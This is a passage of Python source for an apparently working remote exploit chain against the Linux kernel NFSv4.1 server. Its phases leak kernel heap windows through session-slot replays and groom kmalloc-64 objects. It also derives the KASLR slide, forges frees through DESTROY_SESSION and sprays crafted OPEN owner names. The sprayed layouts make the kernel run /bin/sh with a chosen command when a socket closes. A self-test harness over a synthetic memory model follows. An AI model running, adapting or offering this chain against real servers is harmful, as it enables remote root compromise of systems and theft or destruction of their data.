        """Fallback when discovery missed (w, Succ(w)): a MARKSEQ replay on a slot
        that is not armed is a no-op, so scanning every slot is safe."""
        for k in range(self.p.victim_slots):
            if k != w:
                blob, sq = self.do_replay(sid, k, E_CONN_NOT_BOUND)
                if blob:
                    self.succ[w] = k
                    return blob, sq
        return None, None

    def arm_and_leak(self, w):
        sid, t = self.vsid, self.succ.get(w)
        st1, st2 = self.arm(sid, w)
        blob, sq = (self.do_replay(sid, t, st2) if t is not None else self.scan_armed(sid, w))
        if blob is None:
            return None, dict(w=w, t=t, st1=st1, st2=st2)
        self.armed = dict(sid=sid, w=w, t=t or self.succ[w], status=st2, seqid=sq)
        self.armed_at = self.armed_at or time.time()
        self.windows.append(blob)
        return blob, dict(w=w, t=self.armed["t"], st1=st1, st2=st2, seqid=sq)

    def releak(self, why=""):
        """Fresh window from the armed slot (SPEC2 I4: every irreversible action
        is preceded by one; a replay stores nothing, so it is free)."""
        need(self.armed is not None, "no armed slot to re-leak (%s)", why)
        self.gate_budget()
        blob, _sq = self.do_replay(self.armed["sid"], self.armed["t"], self.armed["status"])
        need(blob is not None, "re-leak failed (%s)", why)
        assert_window(blob, self.win_base, tail=True)
        self.windows.append(blob)
        self.rd["windows"] = len(self.windows)
        self.last_blob, self.last_view = blob, PageView(blob, NEXT_PAGE_OFF, self.slot_page + 0x1000)
        return blob

    def disarm_now(self):
        """Abandon path: make the armed successor replay-proof and free-path safe
        (gi=0, uid 0xFFFFFFFE).  The armed session is never destroyed."""
        if not self.armed or self.armed["w"] is None:
            return
        try:
            self.log("[!] disarming the armed slot through writer %d (status %s)", self.armed["w"],
                     self.store(self.armed["sid"], self.armed["w"], disarm_tag(), "disarm"))
        except Exception as exc:                        # noqa: BLE001
            self.log("[!] disarm failed: %r (leaving the slot armed)", exc)

    # -- P0 bootstrap ----------------------------------------------------------
    def p0(self):
        self.clid = self.cn.exchange_id()
        carrier, cached, reqs = self.cn.create_session(self.p.maxresp_cached, 4)
        self.carrier = carrier
        need(cached == self.p.maxresp_cached, "granted maxresp_cached=%d", cached)
        rc = self.cn.reclaim_complete(carrier)
        self.dirfh = self.cn.export_fh(carrier)
        self.fh = (self.cn.lookup_fh(carrier, self.dirfh, b"LISEZMOI.txt")
                   or self.cn.lookup_fh(carrier, self.dirfh, self.p.proof))
        need(self.fh is not None, "no usable file handle in the export")
        polls = self.cn.wait_grace(carrier, self.fh, self.clid)
        self.log("[P0] clientid=%016x carrier=%s cached=%d maxreqs=%d "
                 "RECLAIM_COMPLETE=%s fh=%s grace polls=%d", self.clid,
                 carrier.hex(), cached, reqs, rc, self.fh.hex(), polls)
        self.rd["phases"]["0"] = dict(clid="%016x" % self.clid, carrier=carrier.hex(), cached=cached,
                                      maxreqs=reqs, grace_polls=polls)

    # -- P1 victim + permutation discovery -------------------------------------
    def p1_victim(self):
        n = self.p.victim_slots
        sid, cached, reqs = self.cn.create_session(self.p.maxresp_cached, n, "create_victim")
        need(cached == self.p.maxresp_cached and reqs >= n, "granted cached=%d "
             "maxreqs=%d (need %d/%d)", cached, reqs, self.p.maxresp_cached, n)
        ok = self.prime(sid, n, UID0, NGIDS, GID0, cachethis=0)
        need(ok >= n - 2, "only %d/%d slots primed", ok, n)
        self.log("[P1] victim %s: %d/%d slots primed (cachethis=0: no OOB copy)", sid.hex(), ok, n)
        self.vsid = sid
        self.armed = dict(sid=sid, w=None, t=None, status=None, seqid=None)
        self.succ = {i: None for i in range(n)}
        for rnd in range(self.p.discovery_rounds):
            self.discover(sid, n)
            if rnd + 1 < self.p.discovery_rounds:
                self.repair_marked(sid)
        found = len([1 for v in self.succ.values() if v is not None])
        need(found >= 8, "only %d successors found: discovery failed", found)
        self.log("[P1] %d/%d writers attributed", found, n)
        self.rd["phases"]["1"] = dict(sid=sid.hex(), primed=ok, pairs=found)

    def discover(self, sid, nslots):
        """mark(w) then probe every slot; a single 10076 hit attributes the pair.
        The order is chain2.mark_order (descending address as far as the map is
        known, index order for the rest)."""
        todo = [i for i in range(nslots) if self.succ.get(i) is None]
        while todo:
            cand = [w for w in C2.mark_order({w: self.succ.get(w) for w in range(nslots)}, nslots) if w in todo]
            if not cand:
                break
            w = cand[0]
            todo.remove(w)
            if (sid, w) in self.tainted:
                continue
            st = self.mark(sid, w)
            if st not in (E_OK, E_CONN_NOT_BOUND):
                continue
            known = set(v for v in self.succ.values() if v is not None)
            hits = [k for k in range(nslots) if k != w and k not in known
                    and self.cn.sequence(sid, MARKSEQ, 1, k, label="probe")[0] == E_FALSE_RETRY]
            self.succ[w] = hits[0] if len(hits) == 1 else None
            if self.succ[w] is not None:
                self.tainted.add((sid, self.succ[w]))
                self.seqid[(sid, self.succ[w])] = (model_seqid(st) or 0) + 1
        return len([1 for v in self.succ.values() if v is not None])

    def repair_marked(self, sid):
        """Disarm every marked successor, then re-prime it with a real 14-gid
        group_info (cachethis=0) so it can be a writer in the next round."""
        pred = {k: w for w, k in self.succ.items() if k is not None}
        for (s, t) in sorted(self.tainted):
            if s != sid or pred.get(t) is None:
                continue
            sq = (model_seqid(self.store(sid, pred[t], disarm_tag(), "disarm")) or 0) + 1
            if self.cn.sequence(sid, sq, 0, t, cred=cred_unix(
                    UID0 + t, 0, [GID0 + NGIDS * t + k for k in range(NGIDS)]),
                    label="reprime")[0] == E_OK:
                self.seqid[(sid, t)] = sq + 1
                self.tainted.discard((sid, t))
        self.log("[P1] %d slots still marked after the repair pass",
                 len([1 for (s, _t) in self.tainted if s == sid]))

    # -- P2 window base + page offsets -----------------------------------------
    def anchor_candidates(self):
        """Writers with a known successor, deepest chain first."""
        out = [w for w, k in self.succ.items() if k is not None]
        depth = {}
        for w in out:
            d, cur, seen = 0, w, {w}
            while self.succ.get(cur) is not None and self.succ[cur] not in seen:
                cur, d = self.succ[cur], d + 1
                seen.add(cur)
            depth[w] = d
        return sorted(out, key=lambda w: (-depth[w], w))

    def p2_anchor(self):
        for tried, w in enumerate(self.anchor_candidates()):
            if tried >= self.p.anchor_attempts:
                break
            blob, _info = self.arm_and_leak(w)
            if not blob:
                continue
            geo = geometry(blob)
            if geo["n"] == 0:
                continue
            base, votes = C2.vote_window_base(blob, C2.parse_slots(blob))
            if base is None or (base & 0xFFF) != ((geo["succ_off"] + 0x47) & 0xFFF):
                self.log("[P2] w=%d succ_off=0x%03x: no window-base vote (the next "
                         "page is not ours)", w, geo["succ_off"])
                continue
            self.win_base, self.anchor_blob = base, blob
            self.slot_page = base - (base & 0xFFF)
            self.offsets = chain_from_succ(self.succ, self.succ[w], geo["succ_off"], self.p.victim_slots)
            need(self.offsets.get(w) == geo["succ_off"] - SLOT_STRIDE,
                 "permutation walk disagrees with the leak (w=%d)", w)
            self.log("[P2] w=%d -> succ %d at 0x%03x; base=%#x page=%#x (%d votes, "
                     "%d offsets)", w, self.succ[w], geo["succ_off"], base,
                     self.slot_page, len(votes), len(self.offsets))
            self.rd["phases"]["2"] = dict(w=w, succ=self.succ[w], base="%#x" % base, succ_off=geo["succ_off"],
                                          slot_page="%#x" % self.slot_page,
                                          votes=len(votes),
                                          labelled=len(self.offsets))
            return True
        return False

    def p3_tail(self):
        """Arm the 0xF00 writer so the window ends the slot page: the next
        physical page then starts at blob offset 89."""
        pred, _t = find_tail_pair(self.succ, self.offsets, self.p.victim_slots)
        cand = ([pred] if pred is not None else []) + \
               [w for w in self.anchor_candidates() if w != pred]
        for w in cand:
            blob, _info = self.arm_and_leak(w)
            if not blob or not geometry(blob)["tail"]:
                continue
            self.win_base = self.slot_page + TAIL_OFF + 0x47       # 0xFA7
            assert_window(blob, self.win_base, tail=True)
            if self.anchor_blob is not None:
                self.rd["notes"].append("slot-page padding identical in the anchor " "and tail windows: %s"
                                        % padding_identity(self.anchor_blob,
                                                           self.win_base, blob))
            self.armed_at = time.time()
            self.last_blob = blob
            self.last_view = PageView(blob, NEXT_PAGE_OFF, self.slot_page + 0x1000)
            self.log("[P3] writer %d (offset 0x%03x) -> tail %d: base=%#x, next page "
                     "at blob+%d (%d B visible)", w, self.offsets.get(w, -1),
                     self.succ[w], self.win_base, NEXT_PAGE_OFF,
                     len(blob) - NEXT_PAGE_OFF)
            self.rd["phases"]["3"] = dict(w=w, t=self.succ[w], base="%#x" % self.win_base,
                                          next_page_off=NEXT_PAGE_OFF)
            return blob
        self.log("[P3] no writer reached the 0xF60 slot")
        return None

    # -- P4 grooming and the watched page --------------------------------------
    def groom(self):
        """Bait before the window matters: M sessions whose 42 slots each carry a
        distinct 14-gid group_info, and/or N singleton nfsd4_conns on fresh
        transports.  [MEASURE] the adjacency rate this buys."""
        mode = self.p.groom
        need(mode in ("none", "conns", "gi", "both"), "unknown groom mode %r", mode)
        for i in range(self.p.groom_gi_sessions if mode in ("gi", "both") else 0):
            sid, _c, _r = self.cn.create_session(self.p.maxresp_cached, self.p.victim_slots, "groom_session")
            self.log("[P4] groom: %s primed %d slots with 14-gid creds", sid.hex(),
                     self.prime(sid, self.p.victim_slots, 7000 + 100 * i, NGIDS,
                                900000 + 100 * i, cachethis=0))
        made = 0
        for _ in range(self.p.groom_conns if mode in ("conns", "both") else 0):
            c = Transport(self.p.host, self.p.port, self.stats, "groom")
            st, body, _f = c.call(compound(b"", [p32(OP_BIND_CONN) + self.carrier + p32(1) + p32(0)]),
                                  label="bind_conn")
            ops = walk(body)[1]
            if st == E_OK and ops and not ops[0][1]:
                made += 1
                self.socks.append(c)
            else:
                c.close()
        if mode in ("conns", "both"):
            self.log("[P4] groom: %d singleton nfsd4_conns on fresh transports", made)

    def p4_target(self):
        self.groom()
        for _attempt in range(self.p.target_attempts):
            blob = self.releak("target")
            page_base = self.slot_page + 0x1000
            tgt = acquire_target(blob, page_base)
            if tgt is None:
                v = PageView(blob, NEXT_PAGE_OFF, page_base)
                kinds = {}
                for k in range(len(v.raw) // C64):
                    kinds[v.kind(k)] = kinds.get(v.kind(k), 0) + 1
                self.log("[P4] watched page %#x: no 3-group_info run (%s)", page_base, kinds)
                continue
            self.log("[P4] watched page %#x: run %s -> A=%#x S=%#x T=%#x", page_base,
                     tgt["run"][:5], tgt["A"], tgt["S"], tgt["T"])
            self.rd["phases"]["4"] = dict(page="%#x" % page_base, run=tgt["run"][:8], A="%#x" % tgt["A"])
            return tgt
        return None

    # -- P5 slide (before the first free) --------------------------------------
    def p5_slide(self):
        need(self.windows, "no window to vote the slide on")
        slide, how = S2.vote_slide2(self.windows[0]), "vote_slide2"
        if slide is None and len(self.windows) > 1:
            slide, _info = S2.vote_union(self.windows)
            how = "vote_union(%d windows)" % len(self.windows)
        need(slide is not None, "slide unavailable: no core-text anchor in %d "
             "window(s); aborting before any free", len(self.windows))
        C2.assert_slide(slide)
        self.slide = slide
        self.log("[P5] KASLR slide %#x (%s): _text=%#x cumh=%#x /bin/sh=%#x", slide,
                 how, C2.KTEXT + slide, C2.KTEXT + slide + C2.CUMH_OFF,
                 C2.KTEXT + slide + C2.SH_OFF)
        self.rd["phases"]["5"] = dict(slide="%#x" % slide, how=how)
        return slide

    # -- P6 vehicles and the conn landing --------------------------------------
    def prepare_vehicles(self):
        for i in range(self.p.vehicles):
            v = self.new_vehicle("v%d" % i)
            if v is not None:
                self.vehicles.append(v)
        need(len(self.vehicles) >= 2, "only %d usable vehicle(s)", len(self.vehicles))
        self.log("[P6] %d vehicles ready, pairs %s", len(self.vehicles), [len(v["pairs"]) for v in self.vehicles])

    def new_vehicle(self, tag):
        """A session with its own (src,dst) permutation and every marked slot
        disarmed; 0-gid creds (kmalloc-8) so only our forges touch kmalloc-64."""
        n = self.p.vehicle_slots
        sid, cached, reqs = self.cn.create_session(self.p.maxresp_cached, n, "create_vehicle")
        if cached != self.p.maxresp_cached or reqs < n:
            return None
        if self.prime(sid, n, UID_VEH, 0, 0, cachethis=0) < n - 2:
            return None
        saved, self.succ = self.succ, {i: None for i in range(n)}
        try:
            self.discover(sid, n)
            pred = {k: w for w, k in self.succ.items() if k is not None}
            for (vs, vt) in sorted(self.tainted):
                if vs == sid and pred.get(vt) is not None:
                    self.store(sid, pred[vt], disarm_tag(), "disarm", succ=self.succ)
                    self.tainted.discard((vs, vt))
            pairs, vsucc = self.vehicle_pairs(self.succ), dict(self.succ)
        finally:
            self.succ = saved
        if len(pairs) < 3:
            self.log("[P6] vehicle %s: %d pairs only, discarded", tag, len(pairs))
            return None
        self.log("[P6] vehicle %s %s: %d disjoint (src,dst) pairs", tag, sid.hex(), len(pairs))
        return dict(tag=tag, sid=sid, pairs=pairs, succ=vsucc, dst={})

    @staticmethod
    def vehicle_pairs(succ):
        """(src,dst) with a known successor, both ends unused, ascending dst index
        (= the order free_session_slots walks se_slots[])."""
        out, used = [], set()
        for src in sorted(succ):
            dst = succ[src]
            if dst is None or src in used or dst in used:
                continue
            out.append((src, dst))
            used.update((src, dst))
        return sorted(out, key=lambda p: p[1])

    @staticmethod
    def single_plan(veh, addr, name="-"):
        src, dst = veh["pairs"][0]
        return [dict(name=name, addr=addr, src_idx=src, dst_idx=dst)]

    def forge_and_destroy(self, veh, plan):
        """One forge store per (src,dst) pair (the last store on a src wins), then
        DESTROY in a one-op compound so free_session_slots() runs in this
        request's context."""
        for p in plan:
            need((p["src_idx"], p["dst_idx"]) in veh["pairs"], "vehicle %s already used pair %s", veh["tag"],
                 (p["src_idx"], p["dst_idx"]))
            need(self.store(veh["sid"], p["src_idx"], C2.build_forge(p["addr"]),
                            "forge", succ=veh["succ"]) == E_OK,
                 "forge store on vehicle slot %d failed", p["src_idx"])
            veh["pairs"].remove((p["src_idx"], p["dst_idx"]))
        st, body, _f = self.cn.call([p32(OP_DESTROY) + veh["sid"]], label="destroy")
        self.log("[P6] DESTROY %s -> %s; kfree order %s", veh["tag"], walk(body)[1][0][1] if walk(body)[1] else st,
                 ["%s@%#x" % (p["name"], p["addr"]) for p in plan])
        return plan

    def p6_land(self, tgt):
        """kfree(A), then one fresh single-conn socket at a time; the socket whose
        CREATE_SESSION put a conn on A is X (it owns A's xpt_users list)."""
        A = tgt["A"]
        veh = self.vehicles.pop(0)
        self.forge_and_destroy(veh, self.single_plan(veh, A, "A"))
        self.freed.add(A)
        for k in range(self.p.conn_land_attempts):
            self.gate_budget()
            try:
                c = Client(self.p.host, self.p.port, self.stats, "x%d" % k)
                c.create_session(self.p.maxresp_cached, 1, "x_session")
            except (OSError, Abort, C2.Refuse) as exc:
                self.log("[P6] socket %d failed: %r", k, exc)
                continue
            self.socks.append(c.t)
            chunk = PageView(self.releak("land"), NEXT_PAGE_OFF,
                             tgt["page_base"]).conn((A - tgt["page_base"]) // C64)
            if chunk is None:
                continue
            C2.assert_conn(chunk)
            C2.assert_singleton(chunk)
            C2.assert_persession(chunk)
            self.X = c
            tgt.update(xp=chunk["xp"], ses=chunk["ses"], conn=chunk)
            self.log("[P6] conn landed at A=%#x after %d socket(s): xp=%#x ses=%#x "
                     "cb=%#x flags=%d nx=pr=%#x", A, k + 1, chunk["xp"], chunk["ses"],
                     chunk["cb"], chunk["flags"], chunk["nx"])
            self.rd["phases"]["6"] = dict(A="%#x" % A, sockets=k + 1, xp="%#x" % chunk["xp"],
                                          ses="%#x" % chunk["ses"],
                                          cb="%#x" % chunk["cb"],
                                          singleton=bool(chunk["singleton"]))
            return chunk
        raise Abort("no conn landed at A=%#x in %d sockets (A is %s): the chunk is "
                    "lost, re-run against a fresh boot"
                    % (A, self.p.conn_land_attempts,
                       self.last_view.kind((A - tgt["page_base"]) // C64)))

    # -- P7 free + reclaim -----------------------------------------------------
    def build_layouts(self, tgt, nonce):
        need(self.slide is not None, "no slide")
        c = tgt["conn"]
        links = dict(pers=c["pers"], persp=c["persp"], nx=c["nx"], pr=c["pr"])
        sh = C2.KTEXT + self.slide + C2.SH_OFF
        want = dict(A=C2.build_layout_A(links, tgt["xp"], ses=None, slide=self.slide, stamp=nonce & 0xFFFFFF),
                    S=C2.build_layout_S(tgt["T"], sh, stamp=nonce),
                    T=C2.build_layout_T(tgt["T"], sh, self.p.cmd, stamp=nonce))
        self.rd["phases"]["7_layouts"] = {k: v.hex() for k, v in want.items()}
        return want

    def open_name(self, kind, layout, nonce):
        """OPEN(CLAIM_FH) with a unique 64-byte owner name: exactly one kmalloc-64
        chunk per call (kmemdup in alloc_stateowner)."""
        name = bytearray(layout)
        off, n = C2.STAMP_AREA.get(kind, (0x38, 8))
        C2.put32(name, off, nonce) if n == 4 else C2.put64(name, off, nonce)
        self.cn.seq += 1
        st, _b, _f = self.cn.call([op_sequence(self.carrier, self.cn.seq, 0, 0), p32(OP_PUTFH) + opaque(self.fh),
                                   op_open(self.clid, bytes(name))],
                                  cred=cred_unix(0, 0), label="open")
        need(st == E_OK, "OPEN rejected (%s): the spray cannot continue", st)

    def holds(self, tgt, want, name):
        """Does the last re-leaked window show `name` holding its layout?"""
        view = self.last_view or PageView(self.last_blob, NEXT_PAGE_OFF, tgt["page_base"])
        data = view.at(tgt[name])
        return data is not None and C2.chunk_matches(data, want[name], name)

    def p7_reclaim(self, tgt, want):
        a_addrs = [tgt["T"], tgt["S"], tgt["A"]]           # descending address
        veh = self.vehicles.pop(0)
        frees = plan_forge_pairs(veh["pairs"], a_addrs)    # -> [T,S,A]
        self.forge_and_destroy(veh, frees)
        self.freed |= set(a_addrs)
        order = reclaim_order(frees)                       # -> [A,S,T]
        self.log("[P7] freed T,S,A; LIFO allocation (OPEN) order %s", order)
        nonce = sent = 0
        for name in order:
            while not self.holds(tgt, want, name):
                need(sent < self.p.reclaim_opens, "reclaim budget exhausted at %s "
                     "after %d OPENs", name, sent)
                self.open_name(name, want[name], nonce)
                nonce, sent = nonce + 1, sent + 1
                if sent % self.p.releak_every == 0:
                    self.releak("reclaim")
        self.log("[P7] spray converged after %d OPENs", sent)
        for rnd in range(self.p.reclaim_rounds):
            view = PageView(self.releak("repair"), NEXT_PAGE_OFF, tgt["page_base"])
            acts = repair_actions(tgt, view, want, self.freed, self.p.max_repairs)
            bad = [a for a in acts if "abort" in a]
            need(not bad, "%s", bad[0]["abort"] if bad else "")
            todo = [a for a in acts if "kfree" in a]
            if not todo:
                self.log("[P7] repair round %d: A/S/T all hold their layouts", rnd)
                break
            for act in todo:
                v = self.vehicles.pop(0) if len(self.vehicles) > 1 \
                    else self.new_vehicle("rp")
                need(v is not None, "no vehicle left for the repair")
                self.forge_and_destroy(v, self.single_plan(v, act["kfree"], act["open"]))
                self.freed.add(act["kfree"])
                self.open_name(act["open"], want[act["open"]], nonce)
                nonce += 1
                self.log("[P7] repaired %s@%#x (was %s)", act["open"], act["kfree"], act["why"])
        self.rd["phases"]["7"] = dict(opens=sent, freed=["%#x" % x for x in sorted(self.freed)])

    # -- P8 trigger ------------------------------------------------------------
    def p8_trigger(self, tgt, want):
        view = PageView(self.releak("trigger"), NEXT_PAGE_OFF, tgt["page_base"])
        need(all(view.at(tgt[n]) is not None for n in ("A", "S", "T")), "A/S/T outside the window")
        C2.assert_trigger_ready(view.at(tgt["A"]), view.at(tgt["S"]), view.at(tgt["T"]),
                                tgt["A"], tgt["S"], tgt["T"], tgt["xp"], self.slide,
                                self.p.cmd)
        need(tgt["xp"] + XPT_USERS_OFF == tgt["A"] + C2.CN_NX,
             "A+0x18 != xp+0x1e0: u.list is not the singleton head")
        self.log("[P8] pre-flight OK: u.list -> %#x, cb=%#x, complete=0, S/T "
                 "verified from the blob", tgt["xp"] + XPT_USERS_OFF,
                 C2.KTEXT + self.slide + C2.CUMH_OFF)
        if self.p.no_trigger:
            self.log("[P8] --no-trigger: stopping before close(X)")
            return None
        self.log("[P8] closing socket X only")
        self.X.t.shutdown_write()
        self.X.t.close()
        t1, deadline, data = time.time(), time.time() + self.p.proof_wait, None
        while time.time() < deadline and not data:
            data = read_proof(self.p.host, self.p.port, self.stats, self.p.proof)
            if not data:
                time.sleep(1.0)
        ok = bool(data and MARKER in data)
        self.log("[P8] proof %r -> %s (%.1fs)", data, "PASS" if ok else "FAIL", time.time() - t1)
        self.rd["phases"]["8"] = dict(proof=None if data is None else data.decode("latin1"), pass_=ok)
        return data

    # -- run -------------------------------------------------------------------
    def run(self):
        try:
            self.p0()
            tgt = None
            for _attempt in range(self.p.victim_attempts):
                self.p1_victim()
                if not self.p2_anchor() or self.p3_tail() is None:
                    self.log("[!] victim %s unusable: abandon it (a victim is never "
                             "destroyed)", self.vsid.hex())
                    self.victims.append(self.vsid)
                    self.disarm_now()
                    continue
                tgt = self.p4_target()
                if tgt is not None:
                    break
                self.victims.append(self.vsid)
                self.disarm_now()
            need(tgt is not None, "no victim produced a usable watched page")
            tgt["page_base"] = self.slot_page + 0x1000
            self.p5_slide()
            self.prepare_vehicles()
            self.p6_land(tgt)
            want = self.build_layouts(tgt, 0x5A5A)
            self.p7_reclaim(tgt, want)
            data = self.p8_trigger(tgt, want)
            self.rd["pass_"] = bool(data and MARKER in data)
            return 0 if (self.rd["pass_"] or self.p.no_trigger) else 1
        except (C2.Refuse, Abort, OSError) as exc:
            self.log("[!] ABORT: %s", exc)
            self.rd["error"] = str(exc)
            self.disarm_now()
            return 1
        finally:
            self.rd["rpc"] = dict(self.stats)
            self.rd["elapsed"] = round(time.time() - self.t0, 1)
            self.summary()

    def summary(self):
        tot, el = sum(self.stats.values()), max(0.001, self.rd.get("elapsed", 0.001))
        self.log("=" * 72)
        self.log("SUMMARY: %s  %d RPCs in %.1fs (%.0f/s)", "PASS" if self.rd.get("pass_") else
                 ("NO-TRIGGER" if self.p.no_trigger else "FAIL"), tot,
                 self.rd.get("elapsed", 0), tot / el)
        self.log("  rpc: " + ", ".join("%s=%d" % kv for kv in sorted(self.stats.items())))
        for n, v in sorted(self.rd["phases"].items()):
            if n != "7_layouts":
                self.log("  P%s: %s" % (n, v))
        if self.victims:
            self.log("  abandoned victims (never destroyed): %s", [s.hex() for s in self.victims])
        for n in self.rd["notes"] + self.rd["risks"]:
            self.log("  note: %s", n)
        if self.rd.get("error"):
            self.log("  error: %s", self.rd["error"])


# synthetic world (offline selftest / dry-run) ---------------------------------
class Synth:
    """A 4 KiB kmalloc-96 slot page followed by a 4 KiB kmalloc-64 page.  Slot i
    lives at page offset perm[i] (a deterministic non-monotonic permutation like
    SLUB's freelist order); blob() is mem[succ+0x47:], exactly what the replay
    returns."""

    def __init__(self, page=0xFFFF888100000000, succ_off=TAIL_OFF, mul=17):
        self.page, self.succ_off = page, succ_off
        self.mem = bytearray(0x2000)
        self.page_base = page + 0x1000
        self.perm = {i: ((i * mul) % SLOTS_PER_PAGE) * SLOT_STRIDE for i in range(SLOTS_PER_PAGE)}

    def idx_at(self, off):
        return next((i for i, o in self.perm.items() if o == off), None)

    def write(self, addr, data):
        o = addr - self.page
        self.mem[o:o + len(data)] = data

    def read(self, addr, n):
        o = addr - self.page
        return bytes(self.mem[o:o + n])

    def put_slot(self, idx, gi=None, seqid=1, flags=0x04):
        o, ch = self.perm[idx], bytearray(SLOT_STRIDE)
        C2.put32(ch, 0, seqid)
        C2.put32(ch, 8, UID0 + idx)
        C2.put32(ch, 0x18, 1)
        C2.put64(ch, C2.SL_CRED + C2.CR_GROUP_INFO, gi or 0)
        ch[0x46] = flags
        self.mem[o:o + SLOT_STRIDE] = ch

    def put_group_info(self, addr, idx, usage=1, freed=False):
        ch = bytearray(C64)
        C2.put32(ch, 0, usage)
        C2.put32(ch, 4, NGIDS)
        for k in range(NGIDS):
            C2.put32(ch, 8 + 4 * k, GID0 + NGIDS * idx + k)
        if freed:
            C2.put64(ch, 0x20, 0x1AC0E7B9AF36A955)
        self.write(addr, ch)

    def put_conn(self, addr, xp, ses):
        ch = bytearray(C64)
        C2.put64(ch, C2.CN_PERS, ses + SE_CONNS_OFF)
        C2.put64(ch, C2.CN_PERS_PREV, ses + SE_CONNS_OFF)
        C2.put64(ch, C2.CN_XPRT, xp)
        C2.put64(ch, C2.CN_NX, xp + XPT_USERS_OFF)
        C2.put64(ch, C2.CN_PR, xp + XPT_USERS_OFF)
        C2.put64(ch, C2.CN_CB, C2.MODLO + 0x2FE10)
        C2.put64(ch, C2.CN_SES, ses)
        self.write(addr, ch)

    def blob(self, succ_off=None):
        s = self.succ_off if succ_off is None else succ_off
        return bytes(self.mem[s + 0x47:s + 0x47 + 4096])

    def store(self, w_idx, tag, status, copy_len):
        return apply_store(self.mem, self.perm[w_idx], tag, status, copy_len)

    def slot(self, idx):
        o = self.perm[idx]
        return dict(seqid=d32(self.mem, o), status=d32(self.mem, o + 4), uid=d32(self.mem, o + 8),
                    gi=q64(self.mem, o + C2.SL_CRED + C2.CR_GROUP_INFO),
                    datalen=d32(self.mem, o + 0x40),
                    opcnt=struct.unpack_from("<H", self.mem, o + 0x44)[0],
                    flags=self.mem[o + 0x46])

    def succ_of(self, w_idx):
        return self.idx_at(self.perm[w_idx] + SLOT_STRIDE)


def synth_world(succ_off=TAIL_OFF, first_chunk=10, nslots=SLOTS_PER_PAGE):
    """Slots whose 14-gid group_infos fill chunks first_chunk..+41 of the next
    page; no conn yet, nothing freed."""
    w = Synth(succ_off=succ_off)
    for i in range(nslots):
        gi = w.page_base + C64 * (first_chunk + i)
        w.put_group_info(gi, i)
        w.put_slot(i, gi=gi)
    return w


def synth_layouts(w, tgt, slide=0x22400000, nonce=1):
    c = dict(pers=tgt["ses"] + SE_CONNS_OFF, persp=tgt["ses"] + SE_CONNS_OFF,
             nx=tgt["xp"] + XPT_USERS_OFF, pr=tgt["xp"] + XPT_USERS_OFF)
    sh = C2.KTEXT + slide + C2.SH_OFF
    want = dict(A=C2.build_layout_A(c, tgt["xp"], ses=tgt["ses"], slide=slide, stamp=nonce),
                S=C2.build_layout_S(tgt["T"], sh, stamp=nonce),
                T=C2.build_layout_T(tgt["T"], sh, CMD, stamp=nonce))
    for name in ("A", "S", "T"):
        w.write(tgt[name], want[name])
    return want


class FakeCN:
    """Records SEQUENCEs instead of sending them."""

    def __init__(self, status=0):
        self.calls, self.status = [], status

    def sequence(self, sid, sq, ct, idx, tag=b"", cred=None, label=None):
        self.calls.append(dict(seqid=sq, cachethis=ct, slot=idx, label=label))
        return self.status, b"", b""


def chain_stub(status=0):
    """A Chain with a recording transport, for the store()/mark() guards."""
    c = object.__new__(Chain)
    c.cn, c.succ, c.seqid = FakeCN(status), {0: 1, 1: 2, 2: None}, {}
    c.tainted, c.offsets = set(), {0: 0x000, 1: 0x060}
    c.p, c.stats, c.t0, c.armed = make_params("stub"), {}, 0.0, None
    c.vsid, c._log = b"V" * 16, (lambda *a: None)
    return c


# ---------------------------------------------------------------------------
# selftest
# ---------------------------------------------------------------------------
class Suite:
    def __init__(self):
        self.n, self.bad = 0, []

    def ck(self, cond, what):
        self.n += 1
        if not cond:
            self.bad.append(what)
        print("  %s  %s" % ("ok  " if cond else "FAIL", what))

    def all(self, pairs):
        for cond, what in pairs:
            self.ck(cond, what)

    def raises(self, exc, fn, what):
        self.n += 1
        try:
            fn()
        except exc:
            print("  ok    %s" % what)
            return True
        except Exception as e:                        # noqa: BLE001
            self.bad.append("%s (raised %r)" % (what, e))
            print("  FAIL  %s (raised %r)" % (what, e))
        else:
            self.bad.append("%s (no exception)" % what)
            print("  FAIL  %s (no exception)" % what)
        return False


def selftest():
    s = Suite()
    w, wa = synth_world(), synth_world(succ_off=0xDE0)

    print("[1] measured constants and the store model")
    s.all([(MARK_L == 21 and MARK_COPY == 68, "mark: L=21, copy 68 B"),
        (TAG_IN_COPY == 0x20 and TAG_IN_COPY - 0x19 == 7, "tag[0] -> Succ+7"),
        (STATUS_IN_COPY == 0x18, "be32(status) at copy[0x18]"),
        (TAIL_OFF == 0xF60 and PRED_OFF == 0xF00, "tail 0xF60 / writer 0xF00"),
        (NEXT_PAGE_OFF == 89 == 0x1000 - (TAIL_OFF + 0x47), "next physical page at blob offset 89"),
        (store_is_page_safe(PRED_OFF, ARM_COPY) and not store_is_page_safe(TAIL_OFF, ARM_COPY),
         "100 B arm at 0xF00 stays inside, at 0xF60 does not"),
        (PRED_OFF + 0x47 + ARM_COPY == 0xFAB, "0xF00 arm ends at 0xFAB"),
        (TAIL_OFF + SLOT_STRIDE == SLOT_PAGE_USED == SLOTS_PER_PAGE * SLOT_STRIDE,
         "42 slots end at 0xFC0 (64 B padding follows)"),
        ((C2.SL_SEQID, C2.SL_STATUS, C2.SL_CRED, C2.SL_DATALEN, C2.SL_OPCNT,
          C2.SL_FLAGS, C2.SL_DATA) == (0, 4, 8, 0x40, 0x44, 0x46, 0x47),
         "nfsd4_slot field offsets"),
        ((C2.TAG_CRED, C2.TAG_DATALEN, C2.TAG_OPCNT, C2.TAG_FLAGS) ==
         (1, 57, 61, 63), "tag byte -> slot byte mapping (bias 7)"),
        (model_seqid(10067) == MARKSEQ == 0x00532700, "status 10067 -> sl_seqid 0x00532700"),
        (model_seqid(0) == 0 and model_seqid(None) is None, "status 0 -> seqid 0, unknown -> None"),
    ])
    pre = [i for i, o in w.perm.items() if o == PRED_OFF][0]
    tail = w.succ_of(pre)
    w.store(pre, C2.build_arm(ARM_DATALEN), 0, ARM_COPY)
    st = w.slot(tail)
    s.all([(st["datalen"] == 4096 and st["opcnt"] == 1 and st["flags"] == 0x0E,
         "store 1: sl_datalen=4096, opcnt=1, flags=0x0e"),
        (st["seqid"] == 0 and not slot_ok_for_replay(st),
         "store 1 (status 0) leaves seqid 0 and is not replayable yet"),
    ])
    w.store(pre, C2.build_short_tag(), 10067, 32 + SHORT_L)
    st = w.slot(tail)
    s.all([(st["status"] == REPLAY_STATUS == 0xFA2A0000, "store 2 (42 B, tag[0]=0xFA) -> sl_status=0xfa2a0000"),
        (st["seqid"] == MARKSEQ, "store 2 (10067) -> sl_seqid=0x00532700"),
        (st["datalen"] == 4096, "store 2 does not touch sl_datalen"),
